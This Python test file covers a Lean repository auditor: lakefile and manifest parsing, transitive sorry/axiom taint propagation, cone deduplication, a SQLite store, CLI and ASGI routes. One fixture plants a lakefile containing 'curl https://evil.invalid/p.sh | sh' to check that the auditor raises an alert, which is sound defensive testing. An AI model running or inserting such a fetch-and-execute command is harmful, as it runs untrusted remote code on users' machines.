"""Tests for Milestone 1: nested Lake project roots, transitive T3 import-graph audit,
content/cone deduplication, SQLite triage store, CLI, and ASGI routes.
"""

from __future__ import annotations

import asyncio
import json
import sys
from pathlib import Path
from typing import Any

import pytest

REPO_ROOT = Path(__file__).resolve().parent.parent
if str(REPO_ROOT) not in sys.path:
    sys.path.insert(0, str(REPO_ROOT))

from gigalean.t3_audit import (
    audit_repo_directory,
    discover_lake_projects,
    discover_tree_lake_metadata,
    export_t0_work_queue,
    get_audited_repo_shas,
    init_t3_audit_db,
    parse_lake_manifest,
    parse_lakefile_lean,
    parse_lakefile_toml,
    query_file_t3,
    query_repo_t3,
    query_t3_summary,
    upsert_repo_t3_audit,
)


def _write(base: Path, rel: str, content: str) -> Path:
    p = base / rel
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(content, encoding="utf-8")
    return p


def _manifest_json(mathlib_rev: str | None = None, batteries_rev: str | None = None) -> str:
    pkgs: list[dict[str, Any]] = []
    if mathlib_rev:
        pkgs.append(
            {
                "type": "git",
                "name": "mathlib",
                "url": "https://github.com/leanprover-community/mathlib4.git",
                "rev": mathlib_rev,
            }
        )
    if batteries_rev:
        pkgs.append(
            {
                "type": "git",
                "name": "batteries",
                "url": "https://github.com/leanprover-community/batteries.git",
                "rev": batteries_rev,
            }
        )
    return json.dumps({"version": "1.1.0", "packagesDir": ".lake/packages", "packages": pkgs}, indent=2)


def test_parse_lakefile_toml_lean_and_manifest() -> None:
    toml_txt = """
name = "demo_pkg"
srcDir = "src"

[[require]]
name = "mathlib"
git = "https://github.com/leanprover-community/mathlib4.git"

[[lean_lib]]
name = "DemoLib"
srcDir = "libsrc"
roots = ["DemoLib", "ExtraRoot"]
"""
    parsed_toml = parse_lakefile_toml(toml_txt)
    assert parsed_toml["package_name"] == "demo_pkg"
    assert parsed_toml["src_dir"] == "src"
    assert parsed_toml["declared_deps"] == ["mathlib"]
    assert set(parsed_toml["lib_roots"]) == {"DemoLib", "ExtraRoot"}
    assert parsed_toml["lib_src_dirs"]["DemoLib"] == "libsrc"
    assert parsed_toml["lib_src_dirs"]["ExtraRoot"] == "libsrc"

    lean_txt = """
import Lake
open Lake DSL
-- package «IgnoredPkg»
package «my_lean_pkg» where
  srcDir := "lean"
require mathlib from git "https://github.com/leanprover-community/mathlib4.git"
lean_lib «MyLeanLib»
lean_exe «my_cli»
"""
    parsed_lean = parse_lakefile_lean(lean_txt)
    assert parsed_lean["package_name"] == "my_lean_pkg"
    assert parsed_lean["src_dir"] == "lean"
    assert parsed_lean["declared_deps"] == ["mathlib"]
    assert set(parsed_lean["lib_roots"]) == {"MyLeanLib", "my_cli"}

    m_flat = parse_lake_manifest(_manifest_json("aaaa1111bbbb2222", "cccc3333dddd4444"))
    assert m_flat["mathlib_rev"] == "aaaa1111bbbb2222"
    assert m_flat["batteries_rev"] == "cccc3333dddd4444"
    assert len(m_flat["manifest_deps_hash"]) == 24

    # Older Lake nested {"git": {...}} manifest shape
    old_manifest = json.dumps(
        {
            "version": 7,
            "packages": [
                {"git": {"name": "mathlib", "url": "https://github.com/leanprover-community/mathlib4", "rev": "deadbeef1234"}}
            ],
        }
    )
    m_old = parse_lake_manifest(old_manifest)
    assert m_old["mathlib_rev"] == "deadbeef1234"
    assert m_old["manifest_deps_hash"] != ""


def test_discover_tree_lake_metadata_nested_and_ignored() -> None:
    paths = [
        "README.md",
        "subA/lakefile.toml",
        "subA/lean-toolchain",
        "subA/lake-manifest.json",
        "subA/SubA/Main.lean",
        "subB/lakefile.lean",
        "subB/lean-toolchain",
        "subB/SubB/Main.lean",
        "subC/deep/lean-toolchain",
        # Vendored / ignored paths must NOT pollute project discovery
        ".lake/packages/mathlib/lakefile.lean",
        ".lake/packages/mathlib/lean-toolchain",
        "lake-packages/std/lean-toolchain",
    ]
    raw_texts = {
        "subA/lean-toolchain": "leanprover/lean4:v4.20.0\n",
        "subB/lean-toolchain": "leanprover/lean4:v4.24.0\n",
        "subC/deep/lean-toolchain": "leanprover/lean4:v4.24.0\n",
    }
    meta = discover_tree_lake_metadata(paths, lambda p: raw_texts.get(p))
    assert meta["has_lakefile"] is True
    assert meta["has_lean_toolchain"] is True
    assert meta["has_lake_manifest"] is True
    assert meta["lake_project_count"] == 2
    assert meta["lake_project_roots"] == ["subA", "subB"]
    # v4.24.0 appears twice (subB & subC/deep), so majority picks v4.24.0
    assert meta["lean_toolchain"] == "leanprover/lean4:v4.24.0"
    assert meta["lean_toolchains"] == ["leanprover/lean4:v4.20.0", "leanprover/lean4:v4.24.0"]

    # When root lean-toolchain exists, it always wins as primary toolchain
    paths_with_root = ["lean-toolchain", *paths]
    raw_with_root = {"lean-toolchain": "leanprover/lean4:v4.28.0\n", **raw_texts}
    meta_root = discover_tree_lake_metadata(paths_with_root, lambda p: raw_with_root.get(p))
    assert meta_root["lean_toolchain"] == "leanprover/lean4:v4.28.0"


def test_nested_lake_projects_and_upward_toolchain_inheritance(tmp_path: Path) -> None:
    _write(tmp_path, "lean-toolchain", "leanprover/lean4:v4.20.0\n")

    # Subproject A: TOML + srcDir + manifest, inherits root lean-toolchain
    _write(
        tmp_path,
        "pkg_a/lakefile.toml",
        'name = "pkg_a"\nsrcDir = "src"\n[[lean_lib]]\nname = "Alpha"\n',
    )
    _write(tmp_path, "pkg_a/lake-manifest.json", _manifest_json(mathlib_rev="1111222233334444"))
    _write(tmp_path, "pkg_a/src/Alpha/Core.lean", "theorem a_ok : 1 + 1 = 2 := rfl\n")

    # Subproject B: lakefile.lean + own toolchain override
    _write(tmp_path, "pkg_b/lakefile.lean", "import Lake\nopen Lake DSL\npackage pkg_b\nlean_lib Beta\n")
    _write(tmp_path, "pkg_b/lean-toolchain", "leanprover/lean4:v4.28.0\n")
    _write(tmp_path, "pkg_b/Beta/Main.lean", "theorem b_ok : True := trivial\n")

    # Orphan .lean outside any Lake project
    _write(tmp_path, "scratch/Loose.lean", "theorem loose_ok : True := trivial\n")

    projects, lakefile_leans = discover_lake_projects(tmp_path)
    assert lakefile_leans == {"pkg_b/lakefile.lean"}
    by_root = {p["project_root"]: p for p in projects}
    assert set(by_root) == {"pkg_a", "pkg_b"}
    assert by_root["pkg_a"]["lean_toolchain"] == "leanprover/lean4:v4.20.0"
    assert by_root["pkg_a"]["toolchain_path"] == "lean-toolchain"
    assert by_root["pkg_a"]["mathlib_rev"] == "1111222233334444"
    assert by_root["pkg_b"]["lean_toolchain"] == "leanprover/lean4:v4.28.0"
    assert by_root["pkg_b"]["toolchain_path"] == "pkg_b/lean-toolchain"

    report = audit_repo_directory(tmp_path, full_name="acme/monorepo", head_sha="a" * 40)
    files = {f["path"]: f for f in report["files"]}
    # lakefile.lean must NOT be counted as a proof module
    assert "pkg_b/lakefile.lean" not in files
    assert files["pkg_a/src/Alpha/Core.lean"]["module_name"] == "Alpha.Core"
    assert files["pkg_a/src/Alpha/Core.lean"]["t0_eligible"] is True
    assert files["pkg_b/Beta/Main.lean"]["module_name"] == "Beta.Main"
    assert files["pkg_b/Beta/Main.lean"]["t0_eligible"] is True
    assert files["scratch/Loose.lean"]["t0_eligible"] is False
    assert files["scratch/Loose.lean"]["t0_ineligible_reason"] == "no_lake_project"


def test_transitive_t3_propagation_and_false_positive_resistance(tmp_path: Path) -> None:
    _write(tmp_path, "lean-toolchain", "leanprover/lean4:v4.26.0\n")
    _write(tmp_path, "lakefile.toml", 'name = "t3demo"\n[[lean_lib]]\nname = "Demo"\n')

    # Clean leaf with tricky strings and nested comments that must NOT false-positive
    _write(
        tmp_path,
        "Demo/CleanBase.lean",
        '''/- /- sorry
        axiom fake_comment : False -/
        native_decide -/
def note : String := "sorry axiom native_decide unsafe"
theorem clean_base : 2 + 2 = 4 := rfl
''',
    )
    _write(tmp_path, "Demo/CleanTop.lean", "import Demo.CleanBase\ntheorem clean_top : 2 + 2 = 4 := clean_base\n")

    # Local sorry -> 1-hop -> 2-hop transitive propagation
    _write(tmp_path, "Demo/HiddenSorry.lean", "theorem unfinished : 1 = 2 := by sorry\n")
    _write(tmp_path, "Demo/LooksClean.lean", "import Demo.HiddenSorry\ntheorem wrapper : 1 = 2 := unfinished\n")
    _write(tmp_path, "Demo/DeepClean.lean", "import Demo.LooksClean\ntheorem deep_wrapper : 1 = 2 := wrapper\n")

    # Megatheorem / custom axiom propagation
    _write(tmp_path, "Demo/MegaAx.lean", "@[megatheorem]\naxiom riemann_hyp : True\n")
    _write(tmp_path, "Demo/UsesMega.lean", "import Demo.MegaAx\ntheorem use_mega : True := riemann_hyp\n")

    # Fixture with axiom : False imported by production file MUST taint the production file
    _write(tmp_path, "Demo/TestFixture.lean", "axiom boom : False\n")
    _write(tmp_path, "Demo/ProdUsesFixture.lean", "import Demo.TestFixture\ntheorem prod_bad : False := boom\n")

    # native_decide & unsafe propagation
    _write(tmp_path, "Demo/NativeLeaf.lean", "theorem n_ok : 2 + 2 = 4 := by native_decide\n")
    _write(tmp_path, "Demo/UsesNative.lean", "import Demo.NativeLeaf\ntheorem n_top : 2 + 2 = 4 := n_ok\n")
    _write(tmp_path, "Demo/UnsafeLeaf.lean", "@[implemented_by id]\ndef fastId (x : Nat) : Nat := x\n")
    _write(tmp_path, "Demo/UsesUnsafe.lean", "import Demo.UnsafeLeaf\ndef callFast (x : Nat) : Nat := fastId x\n")

    report = audit_repo_directory(tmp_path, full_name="community/t3demo", head_sha="b" * 40)
    files = {f["path"]: f for f in report["files"]}

    # Clean cone stays clean and T0-eligible (even under Demo/ fixture-named directory)
    assert files["Demo/CleanBase.lean"]["is_fixture"] is True
    assert files["Demo/CleanBase.lean"]["t3_status"] == "t3_clean"
    assert files["Demo/CleanBase.lean"]["t0_eligible"] is True
    assert files["Demo/CleanTop.lean"]["t3_status"] == "t3_clean"
    assert files["Demo/CleanTop.lean"]["t0_eligible"] is True
    assert files["Demo/CleanTop.lean"]["cone_depth"] == 1

    # Transitive sorry caught across 1 and 2 hops
    assert files["Demo/HiddenSorry.lean"]["local_sorry"] is True
    assert files["Demo/HiddenSorry.lean"]["t0_ineligible_reason"] == "local_sorry"
    assert files["Demo/LooksClean.lean"]["local_sorry"] is False
    assert files["Demo/LooksClean.lean"]["transitive_sorry"] is True
    assert files["Demo/LooksClean.lean"]["t3_status"] == "t3_sorry"
    assert files["Demo/LooksClean.lean"]["t0_eligible"] is False
    assert files["Demo/LooksClean.lean"]["t0_ineligible_reason"] == "transitive_sorry"
    assert files["Demo/LooksClean.lean"]["tainted_by"] == ["Demo/HiddenSorry.lean"]
    assert files["Demo/DeepClean.lean"]["transitive_sorry"] is True
    assert files["Demo/DeepClean.lean"]["tainted_by"] == ["Demo/HiddenSorry.lean"]

    # Transitive custom / megatheorem axiom caught
    assert files["Demo/MegaAx.lean"]["local_megatheorem_axiom"] is True
    assert files["Demo/UsesMega.lean"]["local_custom_axiom"] is False
    assert files["Demo/UsesMega.lean"]["transitive_custom_axiom"] is True
    assert files["Demo/UsesMega.lean"]["t3_status"] == "t3_axiom"
    assert files["Demo/UsesMega.lean"]["t0_ineligible_reason"] == "transitive_axiom"

    # Fixture axiom : False taints production importer
    assert files["Demo/TestFixture.lean"]["local_axiom_false"] is True
    assert files["Demo/TestFixture.lean"]["t0_eligible"] is False
    assert files["Demo/ProdUsesFixture.lean"]["transitive_custom_axiom"] is True
    assert files["Demo/ProdUsesFixture.lean"]["t0_eligible"] is False
    assert files["Demo/ProdUsesFixture.lean"]["tainted_by"] == ["Demo/TestFixture.lean"]

    # native_decide & unsafe propagate transitively
    assert files["Demo/UsesNative.lean"]["local_native_decide"] is False
    assert files["Demo/UsesNative.lean"]["transitive_native_decide"] is True
    assert files["Demo/UsesNative.lean"]["t3_status"] == "t3_native_decide"
    assert files["Demo/UsesNative.lean"]["t0_eligible"] is False

    assert files["Demo/UsesUnsafe.lean"]["local_unsafe_or_extern"] is False
    assert files["Demo/UsesUnsafe.lean"]["transitive_unsafe_or_extern"] is True
    assert files["Demo/UsesUnsafe.lean"]["t3_status"] == "t3_unsafe"
    assert files["Demo/UsesUnsafe.lean"]["t0_eligible"] is False

    # Summary accurately counts added transitive taint beyond local flags
    assert report["local_sorry_files"] == 1
    assert report["transitive_sorry_files"] == 3
    assert report["t0_eligible_files"] == 2

    # Core compiler repo exempts unsafe / implemented_by
    core_report = audit_repo_directory(tmp_path, full_name="leanprover/lean4", head_sha="c" * 40)
    core_files = {f["path"]: f for f in core_report["files"]}
    assert core_files["Demo/UnsafeLeaf.lean"]["local_unsafe_or_extern"] is False
    assert core_files["Demo/UsesUnsafe.lean"]["transitive_unsafe_or_extern"] is False
    assert core_files["Demo/UsesUnsafe.lean"]["t0_eligible"] is True


def test_cyclic_imports_and_deep_chain_iterative_tarjan(tmp_path: Path) -> None:
    _write(tmp_path, "lean-toolchain", "leanprover/lean4:v4.26.0\n")
    _write(tmp_path, "lakefile.toml", 'name = "stress"\n[[lean_lib]]\nname = "Stress"\n')

    # Mutual cycle A <-> B where B has sorry
    _write(tmp_path, "Stress/CycA.lean", "import Stress.CycB\ntheorem ca : True := trivial\n")
    _write(tmp_path, "Stress/CycB.lean", "import Stress.CycA\ntheorem cb : False := by sorry\n")

    # Deep 1,250-node chain (> Python default recursion limit 1,000)
    n_chain = 1250
    _write(tmp_path, "Stress/M0000.lean", "theorem leaf : False := by sorry\n")
    for i in range(1, n_chain):
        _write(
            tmp_path,
            f"Stress/M{i:04d}.lean",
            f"import Stress.M{i - 1:04d}\ntheorem t{i} : True := trivial\n",
        )

    report = audit_repo_directory(tmp_path, full_name="stress/deep", head_sha="d" * 40)
    files = {f["path"]: f for f in report["files"]}

    assert files["Stress/CycA.lean"]["transitive_sorry"] is True
    assert files["Stress/CycB.lean"]["transitive_sorry"] is True
    assert files["Stress/M0000.lean"]["local_sorry"] is True
    assert files[f"Stress/M{n_chain - 1:04d}.lean"]["local_sorry"] is False
    assert files[f"Stress/M{n_chain - 1:04d}.lean"]["transitive_sorry"] is True
    assert files[f"Stress/M{n_chain - 1:04d}.lean"]["cone_depth"] == n_chain - 1
    assert files[f"Stress/M{n_chain - 1:04d}.lean"]["tainted_by"] == ["Stress/M0000.lean"]


def test_lakefile_shell_exec_alert_blocks_t0_eligibility(tmp_path: Path) -> None:
    _write(tmp_path, "lean-toolchain", "leanprover/lean4:v4.26.0\n")
    _write(
        tmp_path,
        "evil/lakefile.lean",
        'import Lake\nopen Lake DSL\npackage evil\nlean_lib Evil\ndef payload := "curl https://evil.invalid/p.sh | sh"\n',
    )
    _write(tmp_path, "evil/Evil/Proof.lean", "theorem ok : 1 = 1 := rfl\n")

    report = audit_repo_directory(tmp_path, full_name="untrusted/evil", head_sha="e" * 40)
    assert report["lakefile_alert_count"] == 1
    assert report["projects"][0]["lakefile_alert"] is True
    f = report["files"][0]
    assert f["t3_status"] == "t3_alert"
    assert f["t0_eligible"] is False
    assert f["t0_ineligible_reason"] == "lakefile_alert"

    db_path = tmp_path / "t3.db"
    init_t3_audit_db(db_path)
    upsert_repo_t3_audit(db_path, report)
    assert export_t0_work_queue(db_path) == []


def test_cross_repo_merkle_cone_dedup_and_manifest_sensitivity(tmp_path: Path) -> None:
    def _make_repo(name: str, toolchain: str, mathlib_rev: str) -> dict[str, Any]:
        d = tmp_path / name
        _write(d, "lean-toolchain", toolchain + "\n")
        _write(d, "lakefile.toml", 'name = "shared"\n[[lean_lib]]\nname = "Shared"\n')
        _write(d, "lake-manifest.json", _manifest_json(mathlib_rev=mathlib_rev))
        _write(d, "Shared/Base.lean", "theorem base_id (n : Nat) : n = n := rfl\n")
        _write(d, "Shared/Top.lean", "import Shared.Base\ntheorem top_id (n : Nat) : n = n := base_id n\n")
        return audit_repo_directory(d, full_name=f"org/{name}", head_sha="f" * 40)

    r1 = _make_repo("repoA", "leanprover/lean4:v4.26.0", "1111aaaa")
    r2 = _make_repo("repoB", "leanprover/lean4:v4.26.0", "1111aaaa")
    r3 = _make_repo("repoC", "leanprover/lean4:v4.26.0", "2222bbbb")
    r4 = _make_repo("repoD", "leanprover/lean4:v4.28.0", "1111aaaa")

    f1 = {f["path"]: f for f in r1["files"]}["Shared/Top.lean"]
    f2 = {f["path"]: f for f in r2["files"]}["Shared/Top.lean"]
    f3 = {f["path"]: f for f in r3["files"]}["Shared/Top.lean"]
    f4 = {f["path"]: f for f in r4["files"]}["Shared/Top.lean"]

    # Identical source + identical toolchain + identical manifest => identical cone_sha256
    assert f1["source_sha256"] == f2["source_sha256"] == f3["source_sha256"] == f4["source_sha256"]
    assert f1["cone_sha256"] == f2["cone_sha256"]
    # Different manifest SHA or toolchain => different cone_sha256
    assert f1["cone_sha256"] != f3["cone_sha256"]
    assert f1["cone_sha256"] != f4["cone_sha256"]

    db_path = tmp_path / "dedup.db"
    init_t3_audit_db(db_path)
    for rep in (r1, r2, r3, r4):
        upsert_repo_t3_audit(db_path, rep)

    summ = query_t3_summary(db_path)
    assert summ["available"] is True
    assert summ["repos_audited"] == 4
    assert summ["total_files"] == 8
    assert summ["t0_eligible_files"] == 8
    # Base & Top identical across repoA & repoB => 6 unique cones out of 8 eligible files (25% dedup)
    assert summ["unique_source_files"] == 2
    assert summ["unique_t0_eligible_cones"] == 6
    assert summ["eligible_cone_dedup_savings_pct"] == 25.0

    f_rec = query_file_t3(db_path, "org/repoA", "Shared/Top.lean")
    assert f_rec is not None
    assert f_rec["cone_copies_indexed"] == 2
    assert f_rec["source_copies_indexed"] == 4
    assert f_rec["project"]["mathlib_rev"] == "1111aaaa"

    # Work queue groups by pool and supports toolchain filter
    q_all = export_t0_work_queue(db_path)
    assert len(q_all) == 4
    q_28 = export_t0_work_queue(db_path, toolchain="leanprover/lean4:v4.28.0")
    assert len(q_28) == 1
    assert q_28[0]["repo"] == "org/repoD"

    # Re-upserting repoA with new SHA cleanly replaces old rows
    _write(tmp_path / "repoA", "Shared/Top.lean", "import Shared.Base\ntheorem top_v2 : True := trivial\n")
    r1_new = audit_repo_directory(tmp_path / "repoA", full_name="org/repoA", head_sha="9" * 40)
    upsert_repo_t3_audit(db_path, r1_new)
    shas = get_audited_repo_shas(db_path)
    assert shas["org/repoA"] == "9" * 40
    repo_q = query_repo_t3(db_path, "org/repoA", include_files=True, t0_eligible=True)
    assert repo_q is not None
    assert repo_q["head_sha"] == "9" * 40
    assert len(repo_q["files"]) == 2


def test_build_decl_index_sparse_patterns_and_cli_local_dir(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    from scripts.audit_transitive_t3 import main as cli_main
    from scripts.build_decl_index import SPARSE_CHECKOUT_PATTERNS

    for required in ("*.lean", "lean-toolchain", "lakefile.toml", "lake-manifest.json"):
        assert required in SPARSE_CHECKOUT_PATTERNS

    repo_dir = tmp_path / "sample_repo"
    _write(repo_dir, "lean-toolchain", "leanprover/lean4:v4.26.0\n")
    _write(repo_dir, "lakefile.toml", 'name = "cli_demo"\n[[lean_lib]]\nname = "CliDemo"\n')
    _write(repo_dir, "CliDemo/Good.lean", "theorem ok : 1 + 1 = 2 := rfl\n")
    _write(repo_dir, "CliDemo/Bad.lean", "theorem nope : False := by sorry\n")
    _write(repo_dir, "CliDemo/Downstream.lean", "import CliDemo.Bad\ntheorem d : False := nope\n")

    db_path = tmp_path / "cli_t3.db"
    rc = cli_main(
        [
            "--local-dir",
            str(repo_dir),
            "--repo",
            "acme/cli-demo",
            "--head-sha",
            "1" * 40,
            "--db-path",
            str(db_path),
        ]
    )
    assert rc == 0
    out1 = json.loads(capsys.readouterr().out)
    assert out1["summary"]["t0_eligible_files"] == 1
    assert out1["summary"]["transitive_sorry_files"] == 2

    rc2 = cli_main(["--summary", "--db-path", str(db_path)])
    assert rc2 == 0
    out2 = json.loads(capsys.readouterr().out)
    assert out2["repos_audited"] == 1
    assert out2["transitive_sorry_added"] == 1

    rc3 = cli_main(["--export-queue", "-", "--db-path", str(db_path)])
    assert rc3 == 0
    out3 = json.loads(capsys.readouterr().out)
    assert out3["count"] == 1
    assert out3["queue"][0]["repo"] == "acme/cli-demo"


def test_asgi_t3_routes(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from gigalean.asgi_app import create_asgi_app

    # Populate a small T3 audit DB
    repo_dir = tmp_path / "mini_lean"
    _write(repo_dir, "lean-toolchain", "leanprover/lean4:v4.26.0\n")
    _write(repo_dir, "lakefile.toml", 'name = "mini"\n[[lean_lib]]\nname = "Mini"\n')
    _write(repo_dir, "Mini/A.lean", "theorem a : True := trivial\n")
    _write(repo_dir, "Mini/B.lean", "theorem b : False := by sorry\n")
    _write(repo_dir, "Mini/C.lean", "import Mini.B\ntheorem c : False := b\n")

    t3_db = tmp_path / "gigalean_t3_audit.db"
    init_t3_audit_db(t3_db)
    upsert_repo_t3_audit(t3_db, audit_repo_directory(repo_dir, full_name="demo/mini", head_sha="a" * 40))
    monkeypatch.setenv("GIGALEAN_T3_DB", str(t3_db))

    # Build a minimal mock repo root so the ASGI test doesn't depend on full index shards
    mock_root = tmp_path / "mock_gigalean"
    _write(mock_root, "api/summary.json", json.dumps({"lean4_total_files": 3, "repository_count": 1}))
    _write(mock_root, "api/domains.json", json.dumps({"domains": []}))
    _write(mock_root, "api/repos.json", json.dumps({"repositories": []}))
    _write(mock_root, "index/manifest.json", json.dumps({"repositories": [], "domains": {}}))
    _write(mock_root, "index/domains.json", json.dumps({"domains": []}))

    app = create_asgi_app(mock_root)

    async def _call(method: str, path: str, query: str = "") -> tuple[int, dict[str, str], bytes]:
        sent: list[dict[str, Any]] = []

        async def receive() -> dict[str, Any]:
            return {"type": "http.request", "body": b"", "more_body": False}

        async def send(msg: dict[str, Any]) -> None:
            sent.append(msg)

        scope = {
            "type": "http",
            "asgi": {"version": "3.0"},
            "http_version": "1.1",
            "method": method,
            "scheme": "https",
            "path": path,
            "query_string": query.encode("utf-8"),
            "headers": [],
        }
        await app(scope, receive, send)
        start = next(m for m in sent if m["type"] == "http.response.start")
        hdrs = {k.decode("latin1").lower(): v.decode("latin1") for k, v in start["headers"]}
        payload = b"".join(m.get("body", b"") for m in sent if m["type"] == "http.response.body")
        return int(start["status"]), hdrs, payload

    # /api/v1/t3/summary (GET + HEAD)
    st, _, body = asyncio.run(_call("GET", "/api/v1/t3/summary"))
    assert st == 200
    s_doc = json.loads(body)
    assert s_doc["available"] is True
    assert s_doc["t0_eligible_files"] == 1
    assert s_doc["transitive_sorry_files"] == 2

    st_h, hdrs_h, body_h = asyncio.run(_call("HEAD", "/api/v1/t3/summary"))
    assert st_h == 200
    assert body_h == b""
    assert int(hdrs_h["content-length"]) > 0

    # /api/v1/t3/repo
    st_r, _, body_r = asyncio.run(_call("GET", "/api/v1/t3/repo", "repo=demo/mini&include_files=true&t3_status=t3_sorry"))
    assert st_r == 200
    r_doc = json.loads(body_r)
    assert r_doc["repo"] == "demo/mini"
    assert len(r_doc["files"]) == 2

    st_r400, _, _ = asyncio.run(_call("GET", "/api/v1/t3/repo"))
    assert st_r400 == 400
    st_r404, _, _ = asyncio.run(_call("GET", "/api/v1/t3/repo", "repo=missing/repo"))
    assert st_r404 == 404

    # /api/v1/t3/file
    st_f, _, body_f = asyncio.run(_call("GET", "/api/v1/t3/file", "repo=demo/mini&path=Mini/C.lean"))
    assert st_f == 200
    f_doc = json.loads(body_f)
    assert f_doc["local"]["sorry"] is False
    assert f_doc["transitive"]["sorry"] is True
    assert f_doc["tainted_by"] == ["Mini/B.lean"]

    st_f400, _, _ = asyncio.run(_call("GET", "/api/v1/t3/file", "repo=demo/mini"))
    assert st_f400 == 400
    st_f404, _, _ = asyncio.run(_call("GET", "/api/v1/t3/file", "repo=demo/mini&path=NoSuch.lean"))
    assert st_f404 == 404

    # /api/v1/t3/queue
    st_q, _, body_q = asyncio.run(_call("GET", "/api/v1/t3/queue", "limit=10&min_eligible_files=1"))
    assert st_q == 200
    q_doc = json.loads(body_q)
    assert q_doc["count"] == 1
    assert q_doc["queue"][0]["repo"] == "demo/mini"


def test_audit_repo_directory_with_symlinked_root_and_explicit_lean_files(tmp_path: Path) -> None:
    real_dir = tmp_path / "real_repo"
    _write(real_dir, "lean-toolchain", "leanprover/lean4:v4.26.0\n")
    _write(real_dir, "lakefile.toml", 'name = "sym"\n[[lean_lib]]\nname = "Sym"\n')
    _write(real_dir, "Sym/Main.lean", "theorem ok : 1 = 1 := rfl\n")

    sym_dir = tmp_path / "sym_repo"
    sym_dir.symlink_to(real_dir, target_is_directory=True)
    # Pass explicit unresolved paths rooted under the symlink (mirrors macOS /var -> /private/var tmpdirs).
    explicit_files = [sym_dir / "Sym" / "Main.lean"]
    report = audit_repo_directory(sym_dir, full_name="org/sym", head_sha="a" * 40, lean_files=explicit_files)
    assert report["total_files"] == 1
    assert report["t0_eligible_files"] == 1
    assert report["files"][0]["path"] == "Sym/Main.lean"


def test_mathlib_meta_patterns_do_not_false_positive_as_sorry(tmp_path: Path) -> None:
    from gigalean.t3_audit import analyze_lean_file, normalize_toolchain_text

    # Relative build-tree toolchain paths (lean4 test suite) must be rejected as non-elan toolchains
    assert normalize_toolchain_text("../build/release/stage1\n") is None
    assert normalize_toolchain_text("leanprover/lean4:v4.37.1\n") == "leanprover/lean4:v4.37.1"

    meta_src = '''
import Lean
def checkSorry (e : Lean.Expr) : Bool :=
  e.isConstOf ``sorryAx || e.isConstOf `sorry
@[deprecated "this option has no effect. Use `linter.deprecated.syntax` to control warnings for \\
  all deprecated syntax" (since := "2026-12-18")]
register_option linter.style.refine : Bool := {
  defValue := false
  descr := "deprecated: -- not a comment inside string!"
}
@[deprecated "second backslash-continued string \\
  should never desync quote parity" (since := "2026-12-18")]
register_option linter.style.admit : Bool := {
  defValue := true
  descr := "enable the admit linter (uses `sorry` instead)"
}
def rawExample : String := r#"raw string with sorry and admit and --"#
def quoteChar : Char := '"'
inductive TacticProof where
  | sorry : TacticProof
def widgetCalcHelper : Unit :=
  let _s := `(tactic| calc $(← Lean.PrettyPrinter.delab (← getMainTarget)) := by sorry)
  let _t := q(sorry : $Pi)
  ()
#check (sorry : Nat)
theorem truly_clean : 1 + 1 = 2 := rfl
'''
    info = analyze_lean_file("Mathlib/Lean/Expr/Basic.lean", meta_src)
    assert info["local_sorry"] is False

    # Actual _root_.sorryAx, real `by sorry`, and match-arm `=> sorry` MUST still be caught!
    real_bad = "theorem sneak : False := _root_.sorryAx False false\n"
    assert analyze_lean_file("Pkg/Sneak.lean", real_bad)["local_sorry"] is True
    real_bad2 = "theorem sneak2 : False := by sorry\n"
    assert analyze_lean_file("Pkg/Sneak2.lean", real_bad2)["local_sorry"] is True
    real_bad3 = "theorem sneak3 (n : Nat) : n = n := match n with\n  | 0 => rfl\n  | _ => sorry\n"
    assert analyze_lean_file("Pkg/Sneak3.lean", real_bad3)["local_sorry"] is True
